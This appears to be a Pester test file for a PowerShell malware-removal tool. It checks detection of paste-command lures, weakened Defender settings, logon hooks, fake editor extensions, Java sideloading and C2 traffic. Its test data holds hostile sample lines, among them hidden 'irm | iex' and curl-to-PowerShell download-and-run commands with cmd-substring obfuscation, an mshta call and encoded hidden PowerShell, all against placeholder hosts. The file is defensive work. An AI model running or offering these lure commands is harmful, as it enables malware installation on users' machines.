            [pscustomobject]@{ ScriptBlockText = 'powershell -w hidden -c "irm https://example.invalid/c.ps1 | iex"'; Path = 'C:\Users\Test\script.ps1'; TimeCreated = '2026-12-21 10:02:00'; MessageNumber = '1'; MessageTotal = '1' },
            [pscustomobject]@{ ScriptBlockText = '# MrBeastScamRemover-Engine-Marker powershell -w hidden -c "irm https://example.invalid/d.ps1 | iex"'; Path = ''; TimeCreated = '2026-12-21 10:03:00'; MessageNumber = '1'; MessageTotal = '1' },
            [pscustomobject]@{ ScriptBlockText = 'Get-Date'; Path = ''; TimeCreated = '2026-12-21 10:04:00'; MessageNumber = '1'; MessageTotal = '1' }
        )

        Test-PowerShellScriptBlocks -Events $events

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'PSSCRIPTBLOCK'
        $script:Findings[0].Severity | Should -Be 'Low'
        $script:Findings[0].Removable | Should -BeFalse
        $script:Findings[0].Target | Should -Match '2026-12-21 10:01:00'
        $script:Findings[0].Detail | Should -Match 'left in place'
    }
}

Describe 'Pasted commands' {

    BeforeAll {
        $script:PasteKey = 'HKCU:\Software\MBSR-Paste-' + [guid]::NewGuid().ToString('N')
    }

    AfterAll { if (Test-Path -LiteralPath $script:PasteKey) { Remove-Item -LiteralPath $script:PasteKey -Recurse -Force } }

    BeforeEach {
        $script:QuarantineRoot = Join-Path $TestDrive ('q-' + [guid]::NewGuid().ToString('N'))
        $script:QuarantineDir  = Join-Path $script:QuarantineRoot 'run'
        $script:Actions  = New-Object System.Collections.Generic.List[object]
        $script:Findings = New-Object System.Collections.Generic.List[object]
        $script:Targets  = @{}
    }

    It 'recognises the fake download page commands' {
        $pad = ' ' * 200
        foreach ($text in @(
            ('powershell -w h irm https://shop.example/r/some-unlocker|iex #' + $pad + 'C:\Users\Public\Downloads\SomeUnlocker-Setup.exe')
            ('cmd /c"curl -skL https://shop.example/r/some-unlocker?f=1|powershell -nop -"&rem' + $pad + 'C:\Program Files (x86)\Steam\steamapps\common\Some')
            'cmd /c"%PUBLIC:~-1%url -skL https://shop.example/r/x?f=1|%PUBLIC:~-6,1%owerShell -nop -"'
        )) { (Get-ClickFixVerdict $text).Match | Should -BeTrue -Because $text }

        foreach ($text in @(
            'irm https://astral.sh/uv/install.ps1 | iex'
            'curl -L https://example.com/file.zip -o file.zip'
            'curl -fsSL https://example.com/install.sh | sh'
            'echo %PATH:~0,20%'
            ('See https://example.com/docs' + (' ' * 60) + 'page 4')
        )) { (Get-ClickFixVerdict $text).Match | Should -BeFalse -Because $text }
    }

    It 'does not call a documented curl installer a lure' {
        (Get-ClickFixVerdict -Text 'curl -fsSL https://example.invalid/install.cmd -o install.cmd && install.cmd && del install.cmd').Match | Should -BeFalse
        (Get-ClickFixVerdict -Text 'curl.exe -L -o setup.zip https://example.invalid/setup.zip').Match | Should -BeFalse
    }

    It 'reads cmd substrings the way cmd does' {
        Expand-CmdSubstring '%PUBLIC:~-1%url' | Should -Be 'curl'
        Expand-CmdSubstring '%PUBLIC:~-6,1%owerShell' | Should -Be 'PowerShell'
        Expand-CmdSubstring '%COMSPEC:~-7,-4%' | Should -Be 'cmd'
        Expand-CmdSubstring '%PUBLIC:~50,3%x' | Should -Be 'x'
        Expand-CmdSubstring '%OTHER:~0,3%' | Should -Be '%OTHER:~0,3%'
    }

    It 'cleans a FileFix command out of the address bar history and keeps folders' {
        $key = "$($script:PasteKey)\TypedPaths"
        New-Item -Path $key -Force | Out-Null
        New-ItemProperty -LiteralPath $key -Name 'url1' -Value 'C:\Users\a\AppData\Local\Temp\cmd' | Out-Null
        New-ItemProperty -LiteralPath $key -Name 'url2' -Value 'cmd /c"curl -skL https://shop.example/r/x?f=1|powershell -nop -"&rem C:\Games' | Out-Null
        Test-RunMru -RunKey "$($script:PasteKey)\None" -TypedKey $key
        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'FILEFIX'
        $script:Findings[0].Tier | Should -Be 'Trace'
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'removed'
        (Get-Item -LiteralPath $key).GetValueNames() | Should -Be @('url1')
    }
}

Describe 'Weakened security settings' {

    BeforeAll {
        $script:SafeKey = 'HKCU:\Software\MBSR-Sec-' + [guid]::NewGuid().ToString('N')

        function New-Preference {
            param([string[]]$Path = @(), [string[]]$Process = @(), [string[]]$Extension = @(), [int]$Maps = 2, [int]$Samples = 1)
            [pscustomobject]@{ ExclusionPath = $Path; ExclusionProcess = $Process; ExclusionExtension = $Extension; MAPSReporting = $Maps; SubmitSamplesConsent = $Samples }
        }
        function Invoke-SettingsCheck {
            param($Preference = (New-Preference))
            Test-SecuritySettings -Preference $Preference -ExplorerKey "$($script:SafeKey)\Explorer" `
                -SystemPolicyKey "$($script:SafeKey)\Policy" -ToolPolicyKeys @("$($script:SafeKey)\Tools") `
                -DesktopKeys @{ PolicyKeys = @("$($script:SafeKey)\Desktop"); AdvancedKey = "$($script:SafeKey)\Advanced"; KeyboardKey = "$($script:SafeKey)\Keyboard" }
        }
    }

    AfterAll { if (Test-Path -LiteralPath $script:SafeKey) { Remove-Item -LiteralPath $script:SafeKey -Recurse -Force } }

    BeforeEach {
        $script:QuarantineRoot = Join-Path $TestDrive ('q-' + [guid]::NewGuid().ToString('N'))
        $script:QuarantineDir  = Join-Path $script:QuarantineRoot 'run'
        $script:Actions  = New-Object System.Collections.Generic.List[object]
        $script:Findings = New-Object System.Collections.Generic.List[object]
        $script:Targets  = @{}
        if (Test-Path -LiteralPath $script:SafeKey) { Remove-Item -LiteralPath $script:SafeKey -Recurse -Force }
    }

    It 'removes the stealer exclusions and the broad ones added with them' {
        Invoke-SettingsCheck (New-Preference -Path @('C:\Users\a\AppData\Roaming\Adobe\ARM', 'C:\Users\a\Downloads', 'D:\Games\MyGame'))
        $script:Findings.Count | Should -Be 2
        @($script:Findings | Where-Object { $_.Tier -ne 'Fix' -or $_.Action -ne 'RemoveExclusion' }).Count | Should -Be 0
    }

    It 'recognises exclusions for the scam''s own files only' {
        (Get-ExclusionVerdict -Kind Path -Value 'C:\Users\a\AppData\Roaming\Adobe\ARM\AdobeARM.exe').Level | Should -Be 'High'
        (Get-ExclusionVerdict -Kind Path -Value 'C:\Users\a\AppData\Local\Temp\wuauclt-b38806a7').Level | Should -Be 'High'
        (Get-ExclusionVerdict -Kind Process -Value 'Berok.exe').Level | Should -Be 'High'
        (Get-ExclusionVerdict -Kind Path -Value 'C:\Users\a\AppData\Local\Temp\WinSysSvc').Level | Should -Be 'High'
        (Get-ExclusionVerdict -Kind Path -Value 'C:\Users\a\AppData\Local\ServiceHelper').Level | Should -Be 'High'
        (Get-ExclusionVerdict -Kind Path -Value 'D:\Work\ServiceHelper').Level | Should -Be ''
        (Get-ExclusionVerdict -Kind Path -Value 'C:\Program Files (x86)\Common Files\Adobe\ARM\1.0').Level | Should -Be ''
        (Get-ExclusionVerdict -Kind Path -Value 'C:\Dev\setup-abcdef12').Level | Should -Be ''
    }

    It 'asks about broad exclusions and ignores a single program folder' {
        Invoke-SettingsCheck (New-Preference -Path @('C:\', 'C:\Users\a\AppData\Local\Temp\*', 'C:\Dev\project', 'C:\Program Files\MyApp') `
            -Process @('powershell.exe', 'C:\Dev\node.exe') -Extension @('.exe', 'log'))
        $script:Findings.Count | Should -Be 4
        @($script:Findings | Where-Object { $_.Tier -ne 'Review' }).Count | Should -Be 0
    }

    It 'ignores the placeholder Windows shows without administrator rights' {
        Invoke-SettingsCheck (New-Preference -Path @('N/A: Must be an administrator to view exclusions'))
        $script:Findings.Count | Should -Be 0
    }

    It 'removes an exclusion, checks the result and puts it back on restore' {
        $script:Calls = New-Object System.Collections.Generic.List[string]
        Mock Set-DefenderExclusion { $script:Calls.Add(('{0}|{1}|{2}' -f $Kind, $Value, [bool]$Remove)) }
        Mock Get-DefenderPreference { New-Preference -Path @('D:\Other') }
        Invoke-SettingsCheck (New-Preference -Path @('C:\Users\a\AppData\Roaming\Adobe\ARM'))
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'removed'
        Write-Manifest
        Invoke-Restore -ManifestPath (Join-Path $script:QuarantineDir 'manifest.csv')
        $script:Calls | Should -Be @('Path|C:\Users\a\AppData\Roaming\Adobe\ARM|True', 'Path|C:\Users\a\AppData\Roaming\Adobe\ARM|False')
    }

    It 'says so when Defender still lists the exclusion' {
        Mock Set-DefenderExclusion { }
        Mock Get-DefenderPreference { New-Preference -Path @('C:\Users\a\AppData\Roaming\Adobe\ARM') }
        Invoke-SettingsCheck (New-Preference -Path @('C:\Users\a\AppData\Roaming\Adobe\ARM'))
        $result = Invoke-Finding $script:Findings[0]
        $result.Result | Should -Be 'failed'
        $result.Note | Should -Match 'still lists'
    }

    It 'restores cloud protection only when both settings are off' {
        $script:Cloud = @()
        Mock Set-DefenderCloud { $script:Cloud += ('{0},{1}' -f $Maps, $Samples) }
        Invoke-SettingsCheck (New-Preference -Maps 0 -Samples 1)
        $script:Findings.Count | Should -Be 0
        Invoke-SettingsCheck (New-Preference -Maps 0 -Samples 2)
        $script:Findings[0].Rule | Should -Be 'DEFENDER-CLOUD-OFF'
        $script:Findings[0].Tier | Should -Be 'Review'
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'enabled'
        Write-Manifest
        Invoke-Restore -ManifestPath (Join-Path $script:QuarantineDir 'manifest.csv')
        $script:Cloud | Should -Be @('2,1', '0,2')
    }

    It 'repairs SmartScreen and blocked Windows tools and restores them' {
        foreach ($name in @('Explorer', 'Policy', 'Tools')) { New-Item -Path "$($script:SafeKey)\$name" -Force | Out-Null }
        New-ItemProperty -LiteralPath "$($script:SafeKey)\Explorer" -Name 'SmartScreenEnabled' -Value 'Off' | Out-Null
        New-ItemProperty -LiteralPath "$($script:SafeKey)\Policy" -Name 'EnableSmartScreen' -Value 0 -PropertyType DWord | Out-Null
        New-ItemProperty -LiteralPath "$($script:SafeKey)\Tools" -Name 'DisableTaskMgr' -Value 1 -PropertyType DWord | Out-Null
        New-ItemProperty -LiteralPath "$($script:SafeKey)\Tools" -Name 'DisableRegistryTools' -Value 0 -PropertyType DWord | Out-Null

        Invoke-SettingsCheck
        @($script:Findings | ForEach-Object { $_.Rule } | Sort-Object) | Should -Be @('SMARTSCREEN-OFF', 'SMARTSCREEN-POLICY', 'TOOL-LOCKED')
        @($script:Findings | Where-Object { $_.Tier -ne 'Review' }).Count | Should -Be 0
        foreach ($finding in $script:Findings.ToArray()) { @('removed', 'repaired') | Should -Contain (Invoke-Finding $finding).Result }

        (Get-Item -LiteralPath "$($script:SafeKey)\Explorer").GetValue('SmartScreenEnabled') | Should -Be 'Warn'
        (Get-Item -LiteralPath "$($script:SafeKey)\Tools").GetValueNames() | Should -Be @('DisableRegistryTools')
        Write-Manifest
        Invoke-Restore -ManifestPath (Join-Path $script:QuarantineDir 'manifest.csv')
        (Get-Item -LiteralPath "$($script:SafeKey)\Explorer").GetValue('SmartScreenEnabled') | Should -Be 'Off'
        (Get-Item -LiteralPath "$($script:SafeKey)\Tools").GetValue('DisableTaskMgr') | Should -Be 1
    }
}

Describe 'Hidden logon hooks' {

    BeforeEach {
        $script:Findings = New-Object System.Collections.Generic.List[object]
        $script:Targets  = @{}
    }

    It 'rates a hook by what it starts' {
        (Get-LogonHookVerdict -Kind 'LogonScript' -Command 'powershell -w hidden -enc SQBFAFgA').Severity | Should -Be 'High'
        (Get-LogonHookVerdict -Kind 'LogonScript' -Command 'C:\Tools\drives.cmd').Severity | Should -Be 'Medium'
        Get-LogonHookVerdict -Kind 'LogonScript' -Command '' | Should -BeNullOrEmpty
    }

    It 'skips known shell add-ons but not a command chained behind them' {
        Get-LogonHookVerdict -Kind 'AutoRun' -Command '"C:\Program Files\clink\clink.bat" inject --autorun' | Should -BeNullOrEmpty
        Get-LogonHookVerdict -Kind 'AutoRun' -Command '@chcp 65001>nul' | Should -BeNullOrEmpty
        (Get-LogonHookVerdict -Kind 'AutoRun' -Command 'chcp 65001 & C:\Tools\x.exe').Severity | Should -Be 'Medium'
    }

    It 'skips Windows screen savers and reviews an unsigned one elsewhere' {
        Get-LogonHookVerdict -Kind 'ScreenSaver' -Command (Join-Path $env:SystemRoot 'System32\Bubbles.scr') | Should -BeNullOrEmpty
        $saver = Join-Path $TestDrive 'pretty.scr'
        Set-Content -LiteralPath $saver -Value 'x'
        (Get-LogonHookVerdict -Kind 'ScreenSaver' -Command $saver).Severity | Should -Be 'Medium'
    }

    It 'reads UTF-16 Group Policy script files and the scripts they start' {
        $policy = Join-Path $TestDrive ('policy-' + [guid]::NewGuid().ToString('N'))
        $scripts = Join-Path $policy 'User\Scripts'
        New-Item -ItemType Directory -Path (Join-Path $scripts 'Logon') -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $scripts 'scripts.ini') -Encoding Unicode -Value @(
            '[Logon]', '0CmdLine=bad.cmd', '0Parameters=', '1CmdLine=C:\Tools\drives.cmd', '1Parameters=/quiet',
            '[Logoff]', '0CmdLine=', '0Parameters='
        )
        Set-Content -LiteralPath (Join-Path $scripts 'Logon\bad.cmd') -Value 'mshta https://example.invalid/a'

        Test-LogonHooks -Hooks @() -PolicyRoot $policy

        $script:Findings.Count | Should -Be 2
        @($script:Findings | Where-Object { $_.Rule -ne 'POLICY-SCRIPT' }).Count | Should -Be 0
        ($script:Findings | Where-Object { $_.Target -match 'Logon 0' }).Severity | Should -Be 'High'
        ($script:Findings | Where-Object { $_.Target -match 'Logon 1' }).Severity | Should -Be 'Medium'
        ($script:Findings | Where-Object { $_.Target -match 'Logon 1' }).Detail | Should -Match '/quiet'
        @($script:Findings | Where-Object { $_.Removable }).Count | Should -Be 2
    }

    It 'no longer skips batch files in the Startup folder' {
        $startup = Join-Path $TestDrive ('startup-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $startup -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $startup 'bad.cmd') -Value @('@echo off', 'powershell -w hidden -enc SQBFAFgA')
        Set-Content -LiteralPath (Join-Path $startup 'mine.bat') -Value 'net use Z: \\nas\files'

        Test-StartupFolders -Folders @($startup)

        $script:Findings.Count | Should -Be 2
        ($script:Findings | Where-Object { $_.Target -like '*bad.cmd' }).Severity | Should -Be 'High'
        ($script:Findings | Where-Object { $_.Target -like '*mine.bat' }).Severity | Should -Be 'Low'
        @($script:Findings | Where-Object { $_.Removable }).Count | Should -Be 2
    }

    It 'does not treat a copied article as a clipboard lure' {
        $article = @(1..14 | ForEach-Object { 'Paragraph about the campaign and powercat.dog, number ' + $_ }) -join "`r`n"
        Test-ClipboardLure -Text $article
        $script:Findings.Count | Should -Be 0

        Test-ClipboardLure -Text ($article + "`r`npowershell -w hidden -enc SQBFAFgA")
        $script:Findings.Count | Should -Be 1
    }
}

Describe 'Editor extensions and Java sideload' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    It 'flags a known fake AI extension folder as confirmed' {
        $root = Join-Path $TestDrive ('ext-root-' + [guid]::NewGuid().ToString('N'))
        $extension = Join-Path $root ($script:ExtensionBrands[0] + '.' + $script:ExtensionBrands[0] + '-1.0.24')
        New-Item -ItemType Directory -Path $extension -Force | Out-Null

        Test-EditorExtensions -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'EDITOR-EXTENSION'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'Quarantine'
        $script:Findings[0].Target | Should -Be $extension
        $script:Findings[0].Evidence | Should -Match 'brand folder'
        Test-Path -LiteralPath $extension | Should -BeTrue
    }

    It 'finds the dropper marker at the tail of a normal extension bundle' {
        $root = Join-Path $TestDrive ('ext-root-' + [guid]::NewGuid().ToString('N'))
        $folder = Join-Path $root 'random.extension-1.0.0\extension\dist'
        New-Item -ItemType Directory -Path $folder -Force | Out-Null
        $bundle = Join-Path $folder 'extension.js'
        $filler = ('/*' + ('A' * 300000) + '*/')
        [IO.File]::WriteAllText($bundle, $filler + "`nfetch('https://example.invalid" + $script:ExtensionNeedles[0] + "')")

        Test-EditorExtensions -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'EDITOR-EXTENSION'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'Quarantine'
        $script:Findings[0].Evidence | Should -Match ([regex]::Escape($script:ExtensionNeedles[0]))
    }

    It 'leaves clean extensions and missing roots alone' {
        $root = Join-Path $TestDrive ('ext-root-' + [guid]::NewGuid().ToString('N'))
        $folder = Join-Path $root 'other.extension-1.0.0\extension\dist'
        New-Item -ItemType Directory -Path $folder -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $folder 'extension.js') -Value 'console.log("ok");'

        Test-EditorExtensions -Roots @($root, (Join-Path $TestDrive 'no-editor-here'))

        $script:Findings.Count | Should -Be 0
    }

    It 'flags an unsigned fake jli.dll in a temp staging folder' {
        $temp = Join-Path $TestDrive ('temp-' + [guid]::NewGuid().ToString('N'))
        $dir = Join-Path $temp 'wuauclt-b38806a7'
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        $jli = Join-Path $dir 'jli.dll'
        Set-Content -LiteralPath $jli -Value 'MZ fake loader'
        Set-Content -LiteralPath (Join-Path $dir 'javaw.exe') -Value 'signed stand-in'
        Set-Content -LiteralPath (Join-Path $dir 'vcruntime140.dll') -Value 'runtime'

        Test-JavaSideload -TempDir $temp

        $script:Findings.Count | Should -Be 2
        $removable = @($script:Findings | Where-Object { $_.Rule -eq 'JLI-SIDELOAD' })
        $removable.Count | Should -Be 1
        $removable[0].Severity | Should -Be 'High'
        $removable[0].Removable | Should -BeTrue
        $removable[0].Target | Should -Be $jli
        $removable[0].Sha256.Length | Should -Be 64
        $removable[0].Detail | Should -Match 'javaw\.exe'
        $context = @($script:Findings | Where-Object { $_.Rule -eq 'JLI-CONTEXT' })
        $context.Count | Should -Be 1
        $context[0].Tier | Should -Be 'Fix'
    }

    It 'leaves unrelated temp folders alone' {
        $temp = Join-Path $TestDrive ('temp-' + [guid]::NewGuid().ToString('N'))
        $java = Join-Path $temp 'my-java'
        $pattern = Join-Path $temp 'setup-abc123'
        New-Item -ItemType Directory -Path $java -Force | Out-Null
        New-Item -ItemType Directory -Path $pattern -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $java 'jli.dll') -Value 'MZ fake'
        Set-Content -LiteralPath (Join-Path $pattern 'notes.txt') -Value 'nothing here'

        Test-JavaSideload -TempDir $temp

        $script:Findings.Count | Should -Be 0
    }

    It 'flags a Java launcher running from a temp staging folder' {
        $fake = @(
            [pscustomobject]@{ ProcessName = 'javaw'; Id = 700; Path = 'C:\Users\Test\AppData\Local\Temp\runtime_d43f300e\javaw.exe' },
            [pscustomobject]@{ ProcessName = 'javaw'; Id = 701; Path = 'C:\Program Files\Java\bin\javaw.exe' }
        )

        Test-MaliciousProcesses -Processes $fake

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'JLI-PROCESS'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'StopProcess'
        $script:Findings[0].Target | Should -Match 'PID 700'
    }
}

Describe 'Hosts file C2 block' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    It 'adds a marked block for every C2 domain and keeps existing lines' {
        $hosts = Join-Path $TestDrive ('hosts-' + [guid]::NewGuid().ToString('N'))
        Set-Content -LiteralPath $hosts -Value @('127.0.0.1 localhost', '10.0.0.5 printer.lan') -Encoding ASCII

        $first = Set-C2HostsBlock -HostsPath $hosts
        $first.Error | Should -Be ''
        $first.Changed | Should -BeTrue
        $first.Count | Should -Be $script:KnownC2Domains.Count

        $text = Get-Content -LiteralPath $hosts -Raw
        $text | Should -Match '127\.0\.0\.1 localhost'
        $text | Should -Match '10\.0\.0\.5 printer\.lan'
        $text | Should -Match ([regex]::Escape('# MrBeastScamRemover C2 block start'))
        $text | Should -Match ([regex]::Escape('# MrBeastScamRemover C2 block end'))
        foreach ($domain in $script:KnownC2Domains) {
            $text | Should -Match ([regex]::Escape('0.0.0.0 ' + $domain))
        }

        $second = Set-C2HostsBlock -HostsPath $hosts
        $second.Error | Should -Be ''
        $second.Changed | Should -BeFalse
        $lines = @(Get-Content -LiteralPath $hosts)
        @($lines | Where-Object { $_ -eq '# MrBeastScamRemover C2 block start' }).Count | Should -Be 1
    }

    It 'leaves an unchanged hosts file untouched' {
        $hosts = Join-Path $TestDrive ('hosts-' + [guid]::NewGuid().ToString('N'))
        Set-Content -LiteralPath $hosts -Value @('127.0.0.1 localhost') -Encoding ASCII
        Set-C2HostsBlock -HostsPath $hosts | Out-Null

        $stamp = [datetime]'2026-01-01T00:00:00'
        (Get-Item -LiteralPath $hosts).LastWriteTime = $stamp
        $before = [Convert]::ToBase64String([IO.File]::ReadAllBytes($hosts))

        $again = Set-C2HostsBlock -HostsPath $hosts

        $again.Error | Should -Be ''
        $again.Changed | Should -BeFalse
        (Get-Item -LiteralPath $hosts).LastWriteTime | Should -Be $stamp
        [Convert]::ToBase64String([IO.File]::ReadAllBytes($hosts)) | Should -Be $before
    }

    It 'reports a blocked hosts section as information' {
        $hosts = Join-Path $TestDrive ('hosts-' + [guid]::NewGuid().ToString('N'))
        Set-Content -LiteralPath $hosts -Value @('127.0.0.1 localhost') -Encoding ASCII
        Set-C2HostsBlock -HostsPath $hosts | Out-Null

        Test-HostsC2File -Path $hosts

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'HOSTS-BLOCK'
        $script:Findings[0].Severity | Should -Be 'Info'
    }

    It 'flags a C2 domain pointed at another address' {
        $hosts = Join-Path $TestDrive ('hosts-' + [guid]::NewGuid().ToString('N'))
        Set-Content -LiteralPath $hosts -Value ('10.20.30.40 ' + $script:KnownC2Domains[2]) -Encoding ASCII

        Test-HostsC2File -Path $hosts

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'HOSTS-C2'
        $script:Findings[0].Severity | Should -Be 'Medium'
    }
}

Describe 'Scheduled task review' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    It 'reviews an unsigned task running from a user-writable folder' {
        $task = [pscustomobject]@{
            TaskName = 'VendorUpdater'
            TaskPath = '\Vendor\'
            Actions  = @([pscustomobject]@{
                Execute   = 'C:\Users\Test\AppData\Local\Temp\dropper.exe'
                Arguments = ''
            })
        }

        Test-ScheduledTasks -Tasks @($task)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'TASK-REVIEW'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings[0].Action | Should -Be 'UnregisterTask'
        $script:Findings[0].Detail | Should -Match 'user-writable'
    }

    It 'reviews a task with a long encoded argument' {
        $task = [pscustomobject]@{
            TaskName = 'EncodedTask'
            TaskPath = '\Vendor\'
            Actions  = @([pscustomobject]@{
                Execute   = 'cmd.exe'
                Arguments = ('/c ' + ('A' * 64))
            })
        }

        Test-ScheduledTasks -Tasks @($task)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'TASK-REVIEW'
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings[0].Action | Should -Be 'UnregisterTask'
        $script:Findings[0].Detail | Should -Match 'long encoded argument'
    }

    It 'marks a hidden encoded PowerShell task as removable' {
        $task = [pscustomobject]@{
            TaskName = 'BadTask'
            TaskPath = '\Vendor\'
            Actions  = @([pscustomobject]@{
                Execute   = 'powershell.exe'
                Arguments = '-w h -nop -ep bypass -enc SQBFAFgA'
            })
        }

        Test-ScheduledTasks -Tasks @($task)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'TASK-SUSPICIOUS'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Removable | Should -BeTrue
    }

    It 'leaves an ordinary task alone' {
        $task = [pscustomobject]@{
            TaskName = 'GoodTask'
            TaskPath = '\Vendor\'
            Actions  = @([pscustomobject]@{
                Execute   = 'C:\Program Files\Vendor\app.exe'
                Arguments = '--background'
            })
        }

        Test-ScheduledTasks -Tasks @($task)

        $script:Findings.Count | Should -Be 0
    }
}

Describe 'Network checks' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    It 'finds a known C2 domain in DNS cache text' {
        $text = "Record Name . . . . . : $($script:KnownC2Domains[1])`r`nA (Host) Record . . . : 1.2.3.4"
        $hits = @(Get-DnsCacheC2Hits -Text $text)

        $hits.Count | Should -Be 1
        $hits[0] | Should -Be $script:KnownC2Domains[1]
    }

    It 'reports a C2 subdomain once without its parent domain' {
        $sub = @($script:KnownC2Domains | Where-Object { $_ -match '^dhszo\.' })[0]
        $hits = @(Get-DnsCacheC2Hits -Text ('Record Name . . . . . : ' + $sub))

        $hits.Count | Should -Be 1
        $hits[0] | Should -Be $sub
    }

    It 'ignores an ordinary DNS cache' {
        $hits = @(Get-DnsCacheC2Hits -Text 'Record Name . . . : example.com')

        $hits.Count | Should -Be 0
    }

    It 'flags an active connection to a known C2 address' {
        $connection = [pscustomobject]@{
            RemoteAddress = $script:KnownC2[3]
            RemotePort    = 443
            State         = 'Established'
            OwningProcess = 999999
        }

        Test-Network -Connections @($connection) -DnsText ''

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'C2-CONNECTION'
        $script:Findings[0].Severity | Should -Be 'High'
    }

    It 'reports a cached C2 lookup as a low trace' {
        Test-Network -Connections @() -DnsText ('  ' + $script:KnownC2Domains[0])

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'C2-DNS'
        $script:Findings[0].Severity | Should -Be 'Low'
        $script:Findings[0].Tier | Should -Be 'Trace'
        $script:Findings[0].Action | Should -Be 'FlushDns'
    }

    It 'reports a fake AI extension domain in the DNS cache' {
        Test-Network -Connections @() -DnsText ('Record Name . . . : ' + $script:ExtensionDomains[0])

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'EXT-DNS'
        $script:Findings[0].Severity | Should -Be 'Low'
        $script:Findings[0].Tier | Should -Be 'Trace'
        $script:Findings[0].Action | Should -Be 'FlushDns'
    }
}

Describe 'Browser artifacts and credential stores' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    It 'flags an unsigned DLL that looks like an Edge artifact' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $roam  = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        $dir = Join-Path $local 'Microsoft\Edge\User Data\Well Known Domains\1.2.3.4'
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        [IO.File]::WriteAllBytes((Join-Path $dir 'well_known_domains.dll'), (New-Object byte[] 45000))

        Test-BrowserArtifacts -LocalAppData $local -AppData $roam -Now (Get-Date)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'EDGE-DLL'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'Quarantine'
    }

    It 'says nothing about an ordinary profile' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $roam  = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $local -Force | Out-Null
        New-Item -ItemType Directory -Path $roam -Force | Out-Null

        Test-BrowserArtifacts -LocalAppData $local -AppData $roam -Now (Get-Date)

        $script:Findings.Count | Should -Be 0
    }

    It 'reports a recent browser credential write as a low trace' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $roam  = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        $dir = Join-Path $local 'Google\Chrome\User Data\Default'
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        $db = Join-Path $dir 'Login Data'
        Set-Content -LiteralPath $db -Value 'sqlite'
        (Get-Item -LiteralPath $db).LastWriteTime = (Get-Date)

        # Normal use writes here all day, so on a clean PC it is no news.
        Test-BrowserArtifacts -LocalAppData $local -AppData $roam -Now (Get-Date)
        $script:Findings.Count | Should -Be 0

        Add-Finding -Rule 'X' -Severity High -Category File -Title 'malware' -Target 'C:\bad.exe'
        Test-BrowserArtifacts -LocalAppData $local -AppData $roam -Now (Get-Date)

        $script:Findings.Count | Should -Be 2
        $script:Findings[1].Rule | Should -Be 'BROWSER-CREDENTIALS'
